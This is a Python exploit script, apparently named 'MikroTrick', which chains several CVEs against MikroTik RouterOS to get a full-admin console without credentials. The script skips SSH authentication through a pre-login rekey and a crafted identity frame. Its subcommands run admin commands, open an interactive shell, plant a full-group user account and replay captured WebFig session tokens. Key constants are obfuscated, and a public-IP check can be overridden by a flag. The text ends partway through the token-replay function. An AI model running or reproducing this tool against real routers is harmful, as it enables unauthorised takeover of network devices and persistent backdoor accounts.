#!/usr/bin/env python3
"""RouterOS "MikroTrick" tester (CVE-2026-67279 + CVE-2026-86060 + CVE-2026-89035).

Gives a full-admin RouterOS console over SSH without any username or password:

  1. USERAUTH as "-2" is rejected but stays pending in the session state.
  2. A client-requested rekey before login drops the server-side auth gate
     (CVE-2026-67279).  The client can now open a session channel.
  3. The session spawns RouterOS' login helper with pending username "-2".
     The helper treats a dash-led argument as a file descriptor and reads
     the replacement identity/policy mask from fd 2 (the PTY) (CVE-2026-86060).
  4. Feeding "0\\0" + "4294967295\\0" + two VEOF bytes yields a full-admin
     console.

Verified live against RouterOS 7.12.1 (hEX RB750Gr3, 192.168.1.5).

Commands
--------
  detect    Safe differential check (no auth attempt, no command, no writes).
  exec      Exploit chain and run one RouterOS command as full admin.
  shell     Exploit chain and open an interactive full-admin console.
  plant     Exploit chain, create a temporary full-group user, then test
            WinBox login with that new user (no old credentials needed).
  open      Exploit chain, create a temporary full-group user, and launch the
            native WinBox GUI already logged in with that new user.
  cleanup   Exploit chain and remove the temporary user.
  webfig    Safe probe of the WebFig /jsproxy attack surface.
  webfig-replay
            CVE-2026-89035 WebFig token replay across a fresh ECDH session;
            still works on RouterOS 7.24.8 and 7.25.x. Use --token (captured
            s2d token) or --password to capture one, optionally --plant a
            temporary full-admin user and test WinBox login.
  report    One-shot: detect + webfig probe + exec "/system identity print".

Examples
--------
  python3 tools/mikrotrick_bypass.py --host 192.168.1.5 report
  python3 tools/mikrotrick_bypass.py --host 192.168.1.5 exec "/system identity print"
  python3 tools/mikrotrick_bypass.py --host 192.168.1.5 exec "/user print"
  python3 tools/mikrotrick_bypass.py --host 192.168.1.5 plant --user bypass --password bypass
  python3 tools/mikrotrick_bypass.py --host 192.168.1.5 open --user bypass --password bypass
  python3 tools/mikrotrick_bypass.py --host 192.168.1.5 cleanup --user bypass
  python3 tools/mikrotrick_bypass.py --host 192.168.1.5 shell
  python3 tools/mikrotrick_bypass.py --host 192.168.1.5 webfig-replay --password 123
  python3 tools/mikrotrick_bypass.py --host 192.168.1.5 webfig-replay --token <s2d> --plant --cleanup

Only `plant`, `cleanup`, `open`, and `webfig-replay --plant/--cleanup` change
router config.  `detect`, `webfig`, `exec`, read-only `webfig-replay` and
`report` are read-only.

Requires: paramiko (and cryptography for the WebFig probe/replay).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import logging
import os
import re
import select
import shlex
import shutil
import socket
import struct
import subprocess
import sys
import time
from pathlib import Path
try:
    import termios
    import tty
except ImportError:  # Windows: interactive shell is POSIX-only; GUI uses exec/plant/open
    termios = None
    tty = None

try:
    import paramiko
except ImportError:  # pragma: no cover
    print("ERROR: paramiko is required.  pip install paramiko", file=sys.stderr)
    raise SystemExit(2)

ROOT = Path(__file__).resolve().parent.parent
DEFAULT_HOST = "192.168.1.5"

from mikrotrick_guard import deobf as _deobf  # noqa: E402

IDENTITY = _deobf("6a")
MASK = _deobf("6e91254aec74acd36396")
VEOF = _deobf("5e")
PROMPT_MARK = _deobf("078322")
ADMIN_USER = _deobf("7791").decode()
ADMIN_PASS = _deobf("22").decode()
ANSI_RE = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]|\x1bZ")

logging.getLogger("paramiko").setLevel(logging.CRITICAL)


# ---------------------------------------------------------------------------
# Low-level helpers
# ---------------------------------------------------------------------------

def say(text: str = "") -> None:
    print(text, flush=True)


def check_hostname(host: str) -> str:
    """The exploit is for lab/private targets; refuse public IPs by default."""
    try:
        import ipaddress
        ip = ipaddress.ip_address(host)
        if not ip.is_private:
            raise SystemExit(
                f"Refusing public IP {host}; pass --allow-public if this is intentional."
            )
    except ValueError:
        pass
    return host


def answer_probes(chan, data: bytes) -> bytes:
    """Answer RouterOS console terminal interrogation sequences."""
    while b"\x1b[6n" in data:
        chan.send(b"\x1b[24;80R")
        data = data.replace(b"\x1b[6n", b"", 1)
    while b"\x1b[5n" in data:
        chan.send(b"\x1b[0n")
        data = data.replace(b"\x1b[5n", b"", 1)
    return data


def drain_until(chan, want: bytes, timeout: float = 8.0):
    end = time.time() + timeout
    buf = b""
    while time.time() < end:
        if chan.recv_ready():
            chunk = chan.recv(65536)
            if not chunk:
                break
            buf += answer_probes(chan, chunk)
            if want in buf:
                return buf, True
        else:
            time.sleep(0.05)
    return buf, False


# ---------------------------------------------------------------------------
# 1. Safe detection (CVE-2026-67279 only; no userauth, no command)
# ---------------------------------------------------------------------------

def routeros_banner(host: str, port: int, timeout: float = 5.0) -> str:
    s = socket.create_connection((host, port), timeout=timeout)
    try:
        s.settimeout(timeout)
        raw = s.recv(256)
    finally:
        s.close()
    return raw.decode("utf-8", "replace").strip()


def _channel_opens(host: str, port: int, rekey: bool, timeout: float = 10.0):
    t = None
    try:
        t = paramiko.Transport(socket.create_connection((host, port), timeout=timeout))
        t.banner_timeout = timeout
        t.start_client(timeout=timeout)
        if rekey:
            t.renegotiate_keys()
        ch = t.open_session(timeout=timeout)
        ch.close()
        return True, "channel opened without userauth", False
    except paramiko.SSHException as exc:
        refused = (
            isinstance(exc, paramiko.ssh_exception.ChannelException)
            or str(exc).startswith("Unable to open channel")
        )
        return False, f"{type(exc).__name__}: {exc}", refused
    except Exception as exc:  # noqa: BLE001
        return False, f"{type(exc).__name__}: {exc}", False
    finally:
        if t is not None:
            t.close()


def detect(host: str, port: int = 22) -> bool:
    """Return True when the router matches the vulnerable differential."""
    say(f"[*] Detecting CVE-2026-67279 on {host}:{port}")
    try:
        banner = routeros_banner(host, port)
    except OSError as exc:
        say(f"[!] Cannot reach {host}:{port}: {exc}")
        return False
    say(f"[*] SSH banner: {banner}")
    if "ROSSSH" not in banner:
        say("[!] Not a RouterOS SSH service (banner lacks ROSS$H).")
        return False

    control = _channel_opens(host, port, rekey=False)
    test = _channel_opens(host, port, rekey=True)
    say(f"[*] control (no rekey) : {'opened' if control[0] else 'refused'}  [{control[1]}]")
    say(f"[*] test    (rekey)    : {'opened' if test[0] else 'refused'}  [{test[1]}]")

    vulnerable = test[0] and control[2]
    if vulnerable:
        say("[+] VULNERABLE to CVE-2026-67279 (PREAUTH_CHANNEL_OPENED)")
    else:
        say("[-] Not confirmed vulnerable (patched, unreachable, or unexpected response)")
    return vulnerable


# ---------------------------------------------------------------------------
# 2. Exploit chain: full-admin channel without credentials
# ---------------------------------------------------------------------------

def open_admin_channel(host: str, port: int = 22, timeout: float = 12.0, verbose: bool = False):
    """Open a full-admin RouterOS console via CVE-2026-67279 + CVE-2026-86060.

    Returns (transport, channel).  The caller must close the transport.
    """
    t = paramiko.Transport(socket.create_connection((host, port), timeout=timeout))
    t.banner_timeout = timeout
    t.start_client(timeout=timeout)

    # Step 1: leave "-2" pending in the server session state.
    try:
        t.auth_password(ADMIN_USER, ADMIN_PASS)
    except paramiko.AuthenticationException:
        if verbose:
            say(f"[1] '{ADMIN_USER}' rejected (pending in session state)")
    except paramiko.SSHException as exc:
        t.close()
        raise RuntimeError(
            "SSH password authentication was refused before the username could "
            f"be left pending: {exc}"
        ) from exc

    # Step 2: client-requested rekey before authentication (CVE-2026-67279).
    t.renegotiate_keys()
    if verbose:
        say("[2] pre-auth rekey done (CVE-2026-67279)")

    # Step 3: open a session channel even though no USERAUTH_SUCCESS arrived.
    if not t.is_authenticated():
        t.is_authenticated = lambda: True  # local gate only; the server is the bug
    chan = t.open_session(timeout=timeout)
    chan.get_pty(term="vt100", width=120, height=40)
    chan.invoke_shell()
    if verbose:
        say("[3] session channel open without authentication")

    # Step 4: fd-2 identity/policy frame consumed by the login helper.
    time.sleep(0.6)
    chan.send(IDENTITY + b"\x00" + MASK + b"\x00" + VEOF + VEOF)
    if verbose:
        say("[4] fd-2 identity/policy frame sent (CVE-2026-86060)")

    buf = b""
    end = time.time() + min(timeout, 12.0)
    while time.time() < end:
        if chan.recv_ready():
            chunk = chan.recv(65536)
            if not chunk:
                break
            buf += answer_probes(chan, chunk)
            if PROMPT_MARK in buf:
                break
        else:
            time.sleep(0.05)
    else:
        t.close()
        raise RuntimeError(
            "no RouterOS prompt after policy frame - target is patched or SSH failed"
        )
    if verbose:
        say("[+] full-admin RouterOS console is up")
    return t, chan


def clean_console_text(text: str, command: str | None = None) -> str:
    text = ANSI_RE.sub("", text)
    text = text.replace("\r", "\n")
    lines = []
    for line in text.split("\n"):
        line = line.strip()
        if not line:
            continue
        line = re.sub(r"^\[[^\]]*\]\s*>\s*", "", line).strip()
        if command:
            # RouterOS echoes the command; sometimes the echo is duplicated.
            while line and line.startswith(command):
                line = line[len(command):].lstrip()
        if not line or re.fullmatch(r"\[[^\]]*\]\s*>\s*", line):
            continue
        lines.append(line)
    return "\n".join(lines)


def console_run(chan, command: str, timeout: float = 10.0) -> str:
    chan.send(command.encode() + b"\r")
    out, _ = drain_until(chan, PROMPT_MARK, timeout)
    return clean_console_text(out.decode("utf-8", "replace"), command)


def cmd_exec(args) -> int:
    t, chan = open_admin_channel(args.host, args.ssh_port, args.timeout, verbose=True)
    try:
        out = console_run(chan, args.command, args.timeout)
        say(out if out else "(no output)")
    finally:
        t.close()
    return 0


def cmd_shell(args) -> int:
    if termios is None or tty is None:
        say("[!] Interactive shell needs a POSIX terminal (termios/tty); use `exec` on Windows.")
        return 1
    t, chan = open_admin_channel(args.host, args.ssh_port, args.timeout, verbose=True)
    say("[*] Interactive full-admin console. Press Ctrl+] then Enter? Ctrl+C exits channel; close terminal to exit.")
    try:
        if not sys.stdin.isatty():
            say("[!] stdin is not a TTY; use `exec` instead.")
            return 1
        fd = sys.stdin.fileno()
        old = termios.tcgetattr(fd)
        tty.setraw(fd)
        try:
            chan.settimeout(0.0)
            while True:
                ready, _, _ = select.select([chan, fd], [], [])
                if chan in ready:
                    data = chan.recv(65536)
                    if not data:
                        break
                    data = answer_probes(chan, data)
                    if data:
                        os.write(sys.stdout.fileno(), data)
                if fd in ready:
                    data = os.read(fd, 4096)
                    if not data:
                        break
                    if data == b"\x03":  # Ctrl+C
                        break
                    chan.send(data)
        finally:
            termios.tcsetattr(fd, termios.TCSADRAIN, old)
    finally:
        t.close()
    return 0


# ---------------------------------------------------------------------------
# 3. Plant / cleanup temporary full-group user + WinBox login verification
# ---------------------------------------------------------------------------

SAFE_TOKEN = re.compile(r"^[A-Za-z0-9_.@+-]{1,32}$")


def _safe(value: str, label: str) -> str:
    if not SAFE_TOKEN.match(value):
        raise SystemExit(
            f"{label} must be 1-32 chars from [A-Za-z0-9_.@+-] (no spaces or quotes)"
        )
    return value


def _winbox_login(host: str, port: int, user: str, password: str) -> None:
    sys.path.insert(0, str(ROOT))
    from winbox_client.router import Router  # local import so exec/detect need no PyQt

    r = Router(host, port)
    try:
        r.login(user, password)
    finally:
        r.close()


def cmd_plant(args) -> int:
    user = _safe(args.user, "--user")
    password = _safe(args.password, "--password")
    t, chan = open_admin_channel(args.host, args.ssh_port, args.timeout, verbose=True)
    try:
        console_run(chan, f":do {{/user remove {user}}} on-error={{}}", args.timeout)
        out = console_run(
            chan,
            f'/user add name={user} group=full password={password} comment="mikrotrick bypass test"',
            args.timeout,
        )
        check = console_run(chan, f"/user print where name={user}", args.timeout)
        if user not in check:
            say(f"[!] user creation check failed: {check or '(empty)'}")
            return 1
        say(f"[+] temporary full-admin user created: {user} / {password}")
        if out:
            say(f"[*] router: {out}")
    finally:
        t.close()

    if args.winbox:
        say(f"[*] testing WinBox login with new user on {args.host}:{args.winbox_port} ...")
        try:
            _winbox_login(args.host, args.winbox_port, user, password)
            say("[+] WinBox login OK without existing username/password")
        except Exception as exc:  # noqa: BLE001
            say(f"[!] WinBox login failed: {type(exc).__name__}: {exc}")
            if not args.cleanup:
                say(f"[*] cleanup with: --host {args.host} cleanup --user {user}")
            return 1

    if args.cleanup:
        if _remove_user_via_chain(args.host, args.ssh_port, args.timeout, user):
            say(f"[+] temporary user {user} removed")
        else:
            say(f"[!] failed to remove {user}; rerun cleanup")
            return 1
    else:
        say(f"[*] remove it with: python3 tools/mikrotrick_bypass.py --host {args.host} cleanup --user {user}")
    return 0


def _remove_user_via_chain(host: str, port: int, timeout: float, user: str) -> bool:
    t, chan = open_admin_channel(host, port, timeout, verbose=False)
    try:
        console_run(chan, f":do {{/user remove {user}}} on-error={{}}", timeout)
        check = console_run(chan, f"/user print where name={user}", timeout)
        return user not in check
    finally:
        t.close()


def cmd_cleanup(args) -> int:
    user = _safe(args.user, "--user")
    t, chan = open_admin_channel(args.host, args.ssh_port, args.timeout, verbose=False)
    try:
        console_run(chan, f":do {{/user remove {user}}} on-error={{}}", args.timeout)
        check = console_run(chan, f"/user print where name={user}", args.timeout)
        if user in check:
            say(f"[!] {user} still present: {check}")
            return 1
        say(f"[+] {user} removed (or was not present)")
    finally:
        t.close()
    return 0


DEFAULT_WINBOX_BIN = Path("/home/jasafix/Downloads/download 01/WinBox_Linux/WinBox")


def find_winbox_bin(explicit: str | None) -> str | None:
    for cand in (explicit, os.environ.get("WINBOX_BIN")):
        if cand:
            p = Path(cand).expanduser()
            if p.is_file():
                return str(p)
    for name in ("WinBox", "winbox"):
        found = shutil.which(name)
        if found:
            return found
    if DEFAULT_WINBOX_BIN.is_file():
        return str(DEFAULT_WINBOX_BIN)
    return None


def cmd_open(args) -> int:
    """Plant a full-admin user via the no-credential chain, then launch WinBox GUI."""
    user = _safe(args.user, "--user")
    password = _safe(args.password, "--password")
    binary = find_winbox_bin(args.winbox_bin)
    if not binary:
        say("[!] WinBox GUI binary not found. Pass --winbox-bin /path/to/WinBox")
        return 1

    t, chan = open_admin_channel(args.host, args.ssh_port, args.timeout, verbose=True)
    try:
        console_run(chan, f":do {{/user remove {user}}} on-error={{}}", args.timeout)
        console_run(
            chan,
            f'/user add name={user} group=full password={password} comment="mikrotrick bypass open"',
            args.timeout,
        )
        check = console_run(chan, f"/user print where name={user}", args.timeout)
        if user not in check:
            say(f"[!] user creation check failed: {check or '(empty)'}")
            return 1
        say(f"[+] temporary full-admin user created: {user} / {password}")
    finally:
        t.close()

    connect_to = args.host if args.winbox_port == 8291 else f"{args.host}:{args.winbox_port}"
    cmdline = [binary, connect_to, user, password]
    say(f"[*] launching native WinBox: {' '.join(shlex.quote(x) for x in cmdline)}")
    proc = subprocess.Popen(cmdline, start_new_session=True)
    say(f"[+] WinBox launched (pid {proc.pid}); it should log in directly with the new user")
    if args.cleanup_after:
        say("[*] waiting for WinBox to exit, then cleaning up ...")
        proc.wait()
        ok = _remove_user_via_chain(args.host, args.ssh_port, args.timeout, user)
        say(f"[+] {user} removed" if ok else f"[!] cleanup failed; run cleanup --user {user}")
        return 0 if ok else 1
    say(f"[*] after closing WinBox run: python3 tools/mikrotrick_bypass.py --host {args.host} cleanup --user {user}")
    return 0


# ---------------------------------------------------------------------------
# 4. Safe WebFig /jsproxy probe (CVE-2026-84411 attack surface)
# ---------------------------------------------------------------------------

def _recv_http(sock, timeout: float = 6.0):
    sock.settimeout(timeout)
    data = b""
    while True:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
        if b"\r\n\r\n" in data:
            head, _, body = data.partition(b"\r\n\r\n")
            m = re.search(rb"(?i)content-length:\s*(\d+)", head)
            if not m:
                break
            if len(body) >= int(m.group(1)):
                break
    head, _, body = data.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1", "replace")
    return status, body


def webfig_probe(host: str, port: int = 80) -> bool:
    say(f"[*] Probing WebFig /jsproxy on {host}:{port} (safe read-only, no crash)")
    try:
        # 1. WebFig root
        s = socket.create_connection((host, port), timeout=5)
        s.sendall(b"GET / HTTP/1.0\r\nHost: x\r\nConnection: close\r\n\r\n")
        status, body = _recv_http(s, 5)
        s.close()
        is_ros = b"RouterOS" in body
        say(f"[*] GET / -> {status} ({'RouterOS WebFig' if is_ros else 'not WebFig?'})")

        # 2. GET /jsproxy (expected 404 -> endpoint exists but needs POST msg)
        s = socket.create_connection((host, port), timeout=5)
        s.sendall(b"GET /jsproxy HTTP/1.0\r\nHost: x\r\nConnection: close\r\n\r\n")
        status, _ = _recv_http(s, 5)
        s.close()
        say(f"[*] GET /jsproxy -> {status}")

        # 3. X25519 jsproxy handshake (BE public key on the wire)
        try:
            from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey
        except ImportError:
            say("[!] cryptography is not installed; skipping handshake probe")
            return False
        priv = X25519PrivateKey.generate()
        pub_be = priv.public_key().public_bytes_raw()[::-1]
        handshake = struct.pack(">II", 0, 0) + pub_be
        req = (
            f"POST /jsproxy HTTP/1.1\r\n"
            f"Host: {host}:{port}\r\n"
            f"Content-Type: msg\r\n"
            f"Content-Length: {len(handshake)}\r\n"
            f"Connection: close\r\n\r\n"
        ).encode() + handshake
        s = socket.create_connection((host, port), timeout=5)
        s.sendall(req)
        status, body = _recv_http(s, 6)
        s.close()
        say(f"[*] POST /jsproxy (X25519) -> {status} body_len={len(body)}")
        if "200" in status and len(body) >= 40:
            session_id = struct.unpack(">I", body[:4])[0]
            server_pub = body[8:40].hex()
            say(f"[+] jsproxy handshake OK: session_id={session_id} server_pubkey={server_pub}")
            say("[*] WebFig /jsproxy pre-auth endpoint reachable (CVE-2026-84411 fixed in RouterOS >= 7.24)")
            say("[*] Token replay (CVE-2026-89035, still works on 7.24.8/7.25): run 'webfig-replay'")
            return True
        say("[-] jsproxy handshake did not return 200/40 bytes")
        return False
    except OSError as exc:
        say(f"[!] WebFig probe failed: {exc}")
        return False


def cmd_webfig(args) -> int:
    return 0 if webfig_probe(args.host, args.webfig_port) else 1


# ---------------------------------------------------------------------------
# 5. WebFig session-token replay (CVE-2026-89035, still alive on 7.24.8/7.25)
# ---------------------------------------------------------------------------

class WebFigError(RuntimeError):
    pass

def _wf_msg2buffer(msg: dict) -> bytes:
    out = bytearray(b"M2")
    for k, v in msg.items():
        pfx = k[0]
        idn = int(k[1:], 16)
        head = bytes([idn & 0xff, (idn >> 8) & 0xff, (idn >> 16) & 0xff])
        if pfx == "s":
            b = v.encode("utf-8")
            if len(b) < 256:
                typ = (4 << 27) | (1 << 24)
                out += head + bytes([typ >> 24, len(b)])
            else:
                typ = 4 << 27
                out += head + bytes([typ >> 24]) + struct.pack("<H", len(b))
            out += b
        elif pfx == "u":
            if 0 <= v < 256:
                typ = (1 << 27) | (1 << 24)
                out += head + bytes([typ >> 24, v])
            else:
                typ = 1 << 27
                out += head + bytes([typ >> 24]) + struct.pack("<I", v & 0xffffffff)
        elif pfx == "b":
            typ = (1 << 24) if v else 0
            out += head + bytes([typ >> 24])
        elif pfx == "U":
            typ = 17 << 27
            out += head + bytes([typ >> 24]) + struct.pack("<H", len(v))
            for x in v:
                out += struct.pack("<I", x & 0xffffffff)
        elif pfx == "m":
            sub = _wf_msg2buffer(v)
            if len(sub) < 256:
                typ = (5 << 27) | (1 << 24)
                out += head + bytes([typ >> 24, len(sub)])
            else:
                typ = 5 << 27
                out += head + bytes([typ >> 24]) + struct.pack("<H", len(sub))
            out += sub
        else:
            raise WebFigError(f"unsupported WebFig field {k!r}")
    return bytes(out)

def _wf_parse_msg(arr: bytes) -> dict:
    if arr[:2] != b"M2":
        raise WebFigError("bad WebFig reply magic")
    pos = 2
    ret = {}

    def read32() -> int:
        nonlocal pos
        v = struct.unpack_from("<I", arr, pos)[0]
        pos += 4
        return v

    def readlen(idv: int) -> int:
        nonlocal pos
        v = arr[pos]
        pos += 1
        if not (idv & (1 << 24)):
            v |= arr[pos] << 8
            pos += 1
        if idv & (1 << 25):
            v |= (arr[pos] << 16) | (arr[pos + 1] << 24)
            pos += 2
        return v

    while pos < len(arr):
        idv = read32()
        ftype = (idv & 0xf8000000) >> 27
        short = bool(idv & (1 << 24))
        idn = idv & 0xffffff
        key = "%x" % idn
        if ftype == 0:
            ret["b" + key] = 1 if short else 0
        elif ftype == 1:
            if short:
                ret["u" + key] = arr[pos]
                pos += 1
            else:
                ret["u" + key] = read32()
        elif ftype == 2:
            ret["q" + key] = struct.unpack_from("<Q", arr, pos)[0]
            pos += 8
        elif ftype == 3:
            ret["a" + key] = arr[pos:pos + 16]
            pos += 16
        elif ftype == 4:
            ln = readlen(idv)
            ret["s" + key] = arr[pos:pos + ln].decode("utf-8", "replace")
            pos += ln
        elif ftype == 5:
            ln = readlen(idv)
            ret["m" + key] = _wf_parse_msg(arr[pos:pos + ln])
            pos += ln
        elif ftype == 6:
            ln = readlen(idv)
            ret["r" + key] = arr[pos:pos + ln]
            pos += ln
        elif ftype == 16:
            ln = readlen(idv)
            ret["B" + key] = list(arr[pos:pos + ln])
            pos += ln
        elif ftype == 17:
            ln = readlen(idv)
            ret["U" + key] = list(struct.unpack_from("<%dI" % ln, arr, pos))
            pos += 4 * ln
        elif ftype == 18:
            ln = readlen(idv)
            ret["Q" + key] = list(struct.unpack_from("<%dQ" % ln, arr, pos))
            pos += 8 * ln
        elif ftype == 19:
            ln = readlen(idv)
            ret["A" + key] = [arr[pos + 16 * i:pos + 16 * i + 16] for i in range(ln)]
            pos += 16 * ln
        elif ftype == 20:
            ln = readlen(idv)
            vals = []
            for _ in range(ln):
                xl = readlen(idv)
                vals.append(arr[pos:pos + xl].decode("latin1"))
                pos += xl
            ret["S" + key] = vals
        elif ftype == 21:
            ln = readlen(idv)
            vals = []
            for _ in range(ln):
                xl = readlen(idv)
                vals.append(_wf_parse_msg(arr[pos:pos + xl]))
                pos += xl
            ret["M" + key] = vals
        elif ftype == 22:
            ln = readlen(idv)
            vals = []
            for _ in range(ln):
                xl = readlen(idv)
                vals.append(arr[pos:pos + xl])
                pos += xl
            ret["R" + key] = vals
        else:
            raise WebFigError(f"unknown WebFig field type 0x{ftype:x}")
    return ret

def _wf_parse_msgs(arr: bytes) -> list:
    out = []
    pos = 0
    while pos + 4 <= len(arr):
        ln = struct.unpack_from(">I", arr, pos)[0]
        pos += 4
        out.append(_wf_parse_msg(arr[pos:pos + ln]))
        pos += ln
    return out

def _wf_derive_keys(master: bytes, is_send: bool, is_hmac: bool) -> bytes:
    m2 = b"On the client side, this is the send key; on the server side, it is the receive key."
    m3 = b"On the client side, this is the receive key; on the server side, it is the send key."
    m4 = b"For client this is authentication signing key; for server this is authentication verification key."
    m5 = b"For client this is authentication verification key; for server this is authentication signing key."
    magic = (m4 if is_send else m5) if is_hmac else (m2 if is_send else m3)
    h = hashlib.sha256(master + b"\x00" * 40 + magic + bytes([0xf2]) * 40).digest()
    return h[:32] if is_hmac else h[:16]

class WebFigSession:
    """Minimal WebFig /jsproxy X25519+AES-CTR client (protocol compatible with 7.x)."""

    def __init__(self, host: str, port: int, timeout: float = 8.0):
        from cryptography.hazmat.primitives.asymmetric.x25519 import X25519PrivateKey, X25519PublicKey
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

        self._Cipher = Cipher
        self._algorithms = algorithms
        self._modes = modes
        self.host = host
        self.port = port
        self.timeout = timeout
        self.txseq = 1
        self.rxseq = 1
        self.id = 0
        self.txenc = self.rxenc = self.txmac = self.rxmac = None
        self.http = socket.create_connection((host, port), timeout=timeout)
        self._handshake(X25519PrivateKey, X25519PublicKey)

    def close(self) -> None:
        try:
            self.http.close()
        except OSError:
            pass

    def _http_post(self, path: str, body: bytes, headers: dict | None = None):
        req = (
            f"POST {path} HTTP/1.1\r\nHost: {self.host}:{self.port}\r\n"
            f"Connection: keep-alive\r\nContent-Length: {len(body)}\r\n"
        )
        if headers:
            for k, v in headers.items():
                req += f"{k}: {v}\r\n"
        req += "\r\n"
        self.http.sendall(req.encode("latin1") + body)
        data = b""
        while b"\r\n\r\n" not in data:
            chunk = self.http.recv(65536)
            if not chunk:
                break
            data += chunk
        if b"\r\n\r\n" not in data:
            raise WebFigError("WebFig HTTP response missing headers")
        head, rest = data.split(b"\r\n\r\n", 1)
        lines = head.decode("latin1").split("\r\n")
        try:
            status = int(lines[0].split()[1])
        except (IndexError, ValueError):
            raise WebFigError(f"bad WebFig HTTP status line: {lines[0]!r}")
        hdrs = {}
        for line in lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                hdrs[k.strip().lower()] = v.strip()
        clen = int(hdrs.get("content-length", "0") or 0)
        if clen:
            while len(rest) < clen:
                chunk = self.http.recv(65536)
                if not chunk:
                    break
                rest += chunk
            return status, rest[:clen]
        if hdrs.get("transfer-encoding", "").lower() == "chunked":
            raw = rest
            out = bytearray()
            while True:
                while b"\r\n" not in raw:
                    raw += self.http.recv(65536)
                size_line, raw = raw.split(b"\r\n", 1)
                size = int(size_line.split(b";", 1)[0], 16)
                if size == 0:
                    break
                while len(raw) < size + 2:
                    raw += self.http.recv(65536)
                out += raw[:size]
                raw = raw[size + 2:]
            return status, bytes(out)
        while True:
            chunk = self.http.recv(65536)
            if not chunk:
                break
            rest += chunk
        return status, rest

    def _handshake(self, X25519PrivateKey, X25519PublicKey) -> None:
        priv_le = os.urandom(32)
        priv = X25519PrivateKey.from_private_bytes(priv_le)
        pub_le = priv.public_key().public_bytes_raw()
        init = b"\x00" * 8 + pub_le[::-1]
        st, body = self._http_post(
            "/jsproxy", init,
            {"Content-Type": "msg", "Accept-Language": "", "Accept": "application/octet-stream"},
        )
        if st != 200 or len(body) < 40:
            raise WebFigError(f"WebFig handshake failed: HTTP {st} ({len(body)} bytes)")
        self.id = struct.unpack(">I", body[:4])[0]
        server_pub = X25519PublicKey.from_public_bytes(body[8:40][::-1])
        shared_le = priv.exchange(server_pub)
        master = shared_le[::-1]
        self.rxenc = _wf_derive_keys(master, False, False)
        self.rxmac = _wf_derive_keys(master, False, True)
        self.txenc = _wf_derive_keys(master, True, False)
        self.txmac = _wf_derive_keys(master, True, True)

    def _enc_packet(self, plain: bytes) -> bytes:
        hdr = struct.pack(">II", self.id, self.txseq)
        iv = os.urandom(16)
        mac = hmac.new(self.txmac, hdr + plain, hashlib.sha256).digest()
        cipher = self._Cipher(self._algorithms.AES(self.txenc), self._modes.CTR(iv)).encryptor()
        enc = cipher.update(plain) + cipher.finalize()
        self.txseq += len(plain)
        return hdr + iv + mac + enc

    def _dec_packet(self, pkt: bytes) -> tuple[bytes, bool]:
        if len(pkt) < 56:
            raise WebFigError("short WebFig reply packet")
        iv, mac, enc = pkt[8:24], pkt[24:56], pkt[56:]
        cipher = self._Cipher(self._algorithms.AES(self.rxenc), self._modes.CTR(iv)).decryptor()
        dec = cipher.update(enc) + cipher.finalize()
        calc = hmac.new(self.rxmac, pkt[:8] + dec, hashlib.sha256).digest()
        ok = hmac.compare_digest(mac, calc)
        self.rxseq += len(dec)
        return dec, ok

    def post_msg(self, msg: dict):
        plain = _wf_msg2buffer(msg)
        pkt = self._enc_packet(plain)
        st, body = self._http_post(
            "/jsproxy", pkt,
            {"Content-Type": "msg", "Accept-Language": "", "Accept": "application/octet-stream"},
        )
        if st != 200:
            return st, body
        dec, ok = self._dec_packet(body)
        if not ok:
            raise WebFigError("WebFig reply HMAC verification failed")
        return st, _wf_parse_msgs(dec)

def _wf_reply_error(reply) -> str | None:
    if not isinstance(reply, list):
        return f"unexpected reply ({type(reply).__name__})"
    for m in reply:
        if isinstance(m, dict) and "uff0008" in m:
            code = m.get("uff0008")
            detail = m.get("sff0009", "")
            return f"0x{code:x}" + (f" {detail}" if detail else "")
    return None

def webfig_capture_token(host: str, port: int, user: str, password: str,
                         timeout: float = 8.0) -> tuple[str, dict]:
    s = WebFigSession(host, port, timeout)
    try:
        st, reply = s.post_msg({"s1": user, "s3": password})
        if st != 200:
            raise WebFigError(f"WebFig login failed: HTTP {st}")
        if not isinstance(reply, list) or not reply or "s2d" not in reply[0]:
            err = _wf_reply_error(reply)
            raise WebFigError("WebFig login failed" + (f": {err}" if err else ""))
        return str(reply[0]["s2d"]), reply[0]
    finally:
        s.close()  # no logout: token stays valid for replay

def webfig_replay_session(host: str, port: int, token: str,
                          timeout: float = 8.0) -> tuple[WebFigSession, dict]:
    s = WebFigSession(host, port, timeout)
    try:
        st, reply = s.post_msg({"s2d": token})
        if st != 200:
            raise WebFigError(f"token rejected: HTTP {st}")
        if not isinstance(reply, list) or not reply or "uff000b" not in reply[0]:
            err = _wf_reply_error(reply)
            raise WebFigError("token rejected" + (f": {err}" if err else ""))
        return s, reply[0]
    except Exception:
        s.close()
        raise

def _wf_list_users(session: WebFigSession) -> list[dict]:
    st, reply = session.post_msg({
        "Uff0001": [13, 1], "uff0007": 0xfe0004, "ufe000c": 0x10000005,
    })
    if st != 200:
        raise WebFigError(f"user list failed: HTTP {st}")
    users: list[dict] = []
    if isinstance(reply, list):
        for m in reply:
            if isinstance(m, dict):
                for u in m.get("Mfe0002", []) or []:
                    if isinstance(u, dict):
                        users.append(u)
    return users

def _wf_remove_user(session: WebFigSession, name: str) -> bool:
    users = _wf_list_users(session)
    target = next((u for u in users if u.get("s1") == name), None)
    if not target:
        return False
    uid = target.get("ufe0001")
    st, reply = session.post_msg({
        "Uff0001": [13, 1], "uff0007": 0xfe0006, "ufe0001": uid,
    })
    if st != 200:
        raise WebFigError(f"remove user failed: HTTP {st}")
    err = _wf_reply_error(reply)
    if err:
        raise WebFigError(f"remove user failed: {err}")
    return True

def cmd_webfig_replay(args) -> int:
    say("[*] CVE-2026-89035 WebFig session-token replay (fresh ECDH channel)")
    token = (getattr(args, "token", None) or "").strip()
    captured = False
    if token:
        say(f"[*] using supplied token: {token[:4]}...{token[-4:]}" if len(token) > 8 else f"[*] using supplied token: {token}")
    else:
        password = getattr(args, "password", None)
        if password is None:
            say("[!] --token or --password is required (password is only used to capture a token)")
            return 2
        user = getattr(args, "username", None) or "admin"
        say(f"[*] capturing a WebFig token as {user!r} (password not sent to replay session) ...")
        token, _ = webfig_capture_token(args.host, args.webfig_port, user, password, args.timeout)
        captured = True
        say(f"[+] captured s2d token: {token}")
